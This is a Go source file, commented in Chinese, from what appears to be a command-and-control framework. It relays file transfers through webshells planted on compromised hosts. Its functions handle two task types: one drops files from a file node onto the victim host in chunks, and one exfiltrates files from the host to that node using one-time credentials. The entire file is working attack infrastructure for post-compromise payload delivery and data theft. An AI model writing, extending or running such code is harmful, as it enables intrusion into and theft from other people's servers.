package bridge

import (
	"context"
	"errors"
	"fmt"
	"io"
	"log"
	"os"
	"path"
	"path/filepath"
	"strings"
	"time"

	"xuantong/sdk/beaconsdk"

	"xuantong/webshelllistener/engines"
)

// 0xA5 / 0xA6 的**监听器中继**实现。
//
// 平台原本的设计是「后门直连文件节点数据面」，那要求后门是一个能自己跑帧协议
// 的植入体。webshell 做不到：它只是一段被 HTTP 调用的脚本，既没有出站能力，
// 也没地方放数据面客户端。所以本节点把这段直连搬到监听器里自己完成：
//
//	0xA5（投递到主机）  文件节点 --PULL--> 监听器 --分片写入--> webshell
//	0xA6（从主机回传）  webshell --分片读取--> 监听器 --PUSH--> 文件节点
//
// 对 master 而言契约完全不变：它照样只铸一次性凭据、把「地址|凭据|…」拼进任务
// 内容，字节流照样不经 master。差别只在中继点从后门挪到了监听器——这也正是
// 「后门不支持的能力由监听器代劳」的通用做法。
//
// 与内置后门的差异只有一处：数据面**路由**不在任务内容里（内置后门写在编译期
// 产物里）。本节点没有编译期产物，所以按第 1 段的地址查本地路由台账
// （filenodes.json，见 filenode.go），没登记就如实报业务失败。

// deliverTask 执行 0xA5：从文件节点拉取对象并分片落地到 webshell 主机。
func (n *Node) deliverTask(ctx context.Context, ses engines.Session, hostID, taskID, content string) (string, error) {
	fs, ok := ses.(engines.FileStreamer)
	if !ok {
		return "", fmt.Errorf("该主机的引擎不支持分片文件写入，无法投递文件")
	}

	addr, cred, filename, targetDir, routeOverride, err := parseDeliver(content)
	if err != nil {
		return "", err
	}
	route, err := n.routeFor(addr, RoutePullHTTP, routeOverride)
	if err != nil {
		return "", err
	}
	target, err := joinLandingPath(targetDir, filename)
	if err != nil {
		return "", err
	}

	tmpDir := filepath.Join(n.dataDir, "tmp")
	if err := os.MkdirAll(tmpDir, 0o700); err != nil {
		return "", fmt.Errorf("准备中转目录失败：%w", err)
	}
	tmpPath := filepath.Join(tmpDir, taskID+".part")
	defer os.Remove(tmpPath)

	// ① 从文件节点拉取到本地中转文件（一次性凭据只在握手首帧用，握手即被消费）。
	total, perr := n.pullToFile(addr, route, cred, tmpPath)
	if perr != nil {
		return "", fmt.Errorf("文件投递失败：%w", perr)
	}
	log.Printf("[relay] 0xA5 host=%s 已拉取 %d 字节 -> 落地 %s", hostID, total, target)

	// ② 分片写入 webshell
	if uerr := uploadLocalFile(ctx, ses, fs, tmpPath, target); uerr != nil {
		return "", fmt.Errorf("文件投递失败：%w", uerr)
	}
	return "上传成功！", nil
}

// exfilTask 执行 0xA6：从 webshell 主机分片读取并把字节流推到文件节点。
func (n *Node) exfilTask(ctx context.Context, ses engines.Session, hostID, content string) (string, error) {
	fs, ok := ses.(engines.FileStreamer)
	if !ok {
		return "", fmt.Errorf("该主机的引擎不支持分片文件读取，无法回传文件")
	}
	addr, cred, targetPath, routeOverride, err := parseExfil(content)
	if err != nil {
		return "", err
	}
	route, err := n.routeFor(addr, RoutePushHTTP, routeOverride)
	if err != nil {
		return "", err
	}

	size, err := fs.FileSize(ctx, targetPath)
	if err != nil {
		return "", fmt.Errorf("目标文件 %s 信息获取失败！%w", targetPath, err)
	}
	if size == 0 {
		return "目标文件：" + targetPath + " 是一个空文件，无法下载", nil
	}

	cli := beaconsdk.NewFSClient(addr, route)
	defer cli.Close()
	if err := cli.Handshake(cred, beaconsdk.FSOpPush); err != nil {
		return "", fmt.Errorf("文件节点握手失败：%w", err)
	}
	rd := &hostFileReader{ctx: ctx, fs: fs, path: targetPath, size: size}
	key, err := cli.PushObject(rd, size, remoteBaseName(targetPath), "")
	if err != nil {
		return "", fmt.Errorf("文件回传失败：%w", err)
	}
	log.Printf("[relay] 0xA6 host=%s 已回传 %d 字节（对象 %s）", hostID, size, key)
	return "下载成功！", nil
}

// pullToFile 用一次性凭据把对象拉到本地文件，返回对象总长。
func (n *Node) pullToFile(addr, route, cred, dst string) (int64, error) {
	cli := beaconsdk.NewFSClient(addr, route)
	defer cli.Close()
	if err := cli.Handshake(cred, beaconsdk.FSOpPull); err != nil {
		return 0, fmt.Errorf("文件节点握手失败：%w", err)
	}
	total := cli.TotalSize()
	f, err := os.Create(dst)
	if err != nil {
		return 0, fmt.Errorf("创建中转文件失败：%w", err)
	}
	defer f.Close()
	if total <= 0 {
		return 0, nil // 空对象：节点会直接回 end
	}
	if err := cli.PullObject(f, total); err != nil {
		return 0, err
	}
	return total, nil
}

// uploadLocalFile 把本地文件按引擎的分片上限写进 webshell。
func uploadLocalFile(ctx context.Context, ses engines.Session, fs engines.FileStreamer, local, target string) error {
	if err := fs.PrepareUpload(ctx, target); err != nil {
		return fmt.Errorf("目标端准备写入失败：%w", err)
	}
	chunk := fs.ChunkLimit()
	if chunk <= 0 {
		chunk = 512 * 1024
	}
	f, err := os.Open(local)
	if err != nil {
		return fmt.Errorf("打开中转文件失败：%w", err)
	}
	defer f.Close()

	buf := make([]byte, chunk)
	var off int64
	for {
		if err := ctx.Err(); err != nil {
			return err
		}
		n, rerr := io.ReadFull(f, buf)
		if n > 0 {
			if err := fs.WriteChunk(ctx, target, off, buf[:n]); err != nil {
				return fmt.Errorf("写入 %s 偏移 %d 失败：%w", target, off, err)
			}
			off += int64(n)
		}
		if rerr == io.EOF || rerr == io.ErrUnexpectedEOF {
			break
		}
		if rerr != nil {
			return fmt.Errorf("读取中转文件失败：%w", rerr)
		}
	}
	if off == 0 {
		// 空文件也要真的落一个 0 字节文件（PrepareUpload 已经建好，这里再写一次空片
		// 以便 PHP / Java / C# 的追加写路径也走到）。
		if err := fs.WriteChunk(ctx, target, 0, nil); err != nil {
			return fmt.Errorf("创建空文件失败：%w", err)
		}
	}
	return nil
}

// hostFileReader 把 webshell 的分片读取包装成 io.Reader，供 PushObject 流式推送：
// 推送端每读一块，监听器就向 webshell 要一块，字节不落本地盘。
type hostFileReader struct {
	ctx  context.Context
	fs   engines.FileStreamer
	path string
	size int64
	off  int64
}

func (r *hostFileReader) Read(p []byte) (int, error) {
	if err := r.ctx.Err(); err != nil {
		return 0, err
	}
	if r.off >= r.size {
		return 0, io.EOF
	}
	want := int64(len(p))
	if remain := r.size - r.off; want > remain {
		want = remain
	}
	data, err := r.fs.ReadChunk(r.ctx, r.path, r.off, int(want))
	if err != nil {
		return 0, err
	}
	if len(data) == 0 {
		return 0, errors.New("主机返回空分片")
	}
	n := copy(p, data)
	r.off += int64(n)
	return n, nil
}

// routeFor 取数据面路由：任务内容若带第 5 段（以 "/" 开头）则优先，否则查台账。
func (n *Node) routeFor(addr string, idx int, override string) (string, error) {
	if strings.HasPrefix(strings.TrimSpace(override), "/") {
		return strings.TrimSpace(override), nil
	}
	fn := n.files.Get(addr)
	if fn == nil {
		return "", fmt.Errorf("未登记文件节点 %s 的数据面路由：请在节点控制台执行 "+
			"filenode-add %s <route0,...,route6>（顺序同文件节点 config.json 的 routes 数组）",
			addr, addr)
	}
	route := fn.Route(idx)
	if route == "" {
		return "", fmt.Errorf("文件节点 %s 未登记 %s 路由（需要 routes[%d]）",
			addr, map[int]string{RoutePullHTTP: "HTTP 拉取", RoutePushHTTP: "HTTP 推送"}[idx], idx)
	}
	return route, nil
}

// parseDeliver 解析 0xA5：`数据面地址|拉取凭据|落地文件名|目标目录`。
// 第 5 段是 additive 的路由覆盖（可选，本平台当前不下发）。
func parseDeliver(content string) (addr, cred, filename, targetDir, route string, err error) {
	parts := strings.Split(content, "|")
	if len(parts) < 4 {
		return "", "", "", "", "", fmt.Errorf("文件上传任务参数错误（需要 4 段，实际 %d 段）", len(parts))
	}
	addr, cred, filename, targetDir = parts[0], parts[1], parts[2], parts[3]
	if len(parts) >= 5 {
		route = parts[4]
	}
	if strings.TrimSpace(addr) == "" || strings.TrimSpace(cred) == "" {
		return "", "", "", "", "", fmt.Errorf("文件上传任务参数错误（地址或凭据为空）")
	}
	if strings.TrimSpace(filename) == "" {
		return "", "", "", "", "", fmt.Errorf("文件上传任务参数错误（落地文件名为空）")
	}
	return addr, cred, filename, targetDir, route, nil
}

// parseExfil 解析 0xA6：`数据面地址|推送凭据|目标文件路径`（第 4 段同样是可选路由）。
func parseExfil(content string) (addr, cred, targetPath, route string, err error) {
	parts := strings.Split(content, "|")
	if len(parts) < 3 {
		return "", "", "", "", fmt.Errorf("文件下载任务参数错误（需要 3 段，实际 %d 段）", len(parts))
	}
	addr, cred, targetPath = parts[0], parts[1], parts[2]
	if len(parts) >= 4 {
		route = parts[3]
	}
	if strings.TrimSpace(addr) == "" || strings.TrimSpace(cred) == "" {
		return "", "", "", "", fmt.Errorf("文件下载任务参数错误（地址或凭据为空）")
	}
	if strings.TrimSpace(targetPath) == "" {
		return "", "", "", "", fmt.Errorf("文件下载任务参数错误（目标路径为空）")
	}
	return addr, cred, targetPath, route, nil
}

// joinLandingPath 拼落地路径：master 给的目标目录一般带尾分隔符（`/` 或 `\`），
// 没带时按目录本身的分隔符补一个，Windows 路径不能被换成 `/`。
func joinLandingPath(dir, filename string) (string, error) {
	d := strings.TrimSpace(dir)
	if d == "" {
		return "", errors.New("目标目录为空")
	}
	sep := "/"
	if strings.Contains(d, "\\") {
		sep = "\\"
	}
	if strings.HasSuffix(d, "/") || strings.HasSuffix(d, "\\") {
		return d + filename, nil
	}
	return d + sep + filename, nil
}

// remoteBaseName 取远端路径的文件名部分（同时认 `/` 与 `\`，不依赖运行平台）。
func remoteBaseName(p string) string {
	p = strings.TrimRight(strings.TrimSpace(p), `/\`)
	if p == "" {
		return ""
	}
	if i := strings.LastIndexAny(p, `/\`); i >= 0 {
		p = p[i+1:]
	}
	if p == "" {
		p = path.Base(p)
	}
	return p
}

// redactContent 给任务日志用的内容摘要：0xA5/0xA6 的第 2 段是一次性凭据，
// 落盘与回给 master 之前必须抹掉（凭据只在内存里活到那次握手）。
func redactContent(typ, content string) string {
	switch typ {
	case TaskDownload, TaskUpload:
		parts := strings.Split(content, "|")
		if len(parts) >= 2 {
			parts[1] = "***"
		}
		return strings.Join(parts, "|")
	}
	return content
}

// timeoutFor 按任务类型给执行预算：文件中继与命令不是同一个量级。
func timeoutFor(typ string) time.Duration {
	switch typ {
	case TaskDownload, TaskUpload:
		return 30 * time.Minute
	}
	return 60 * time.Second
}
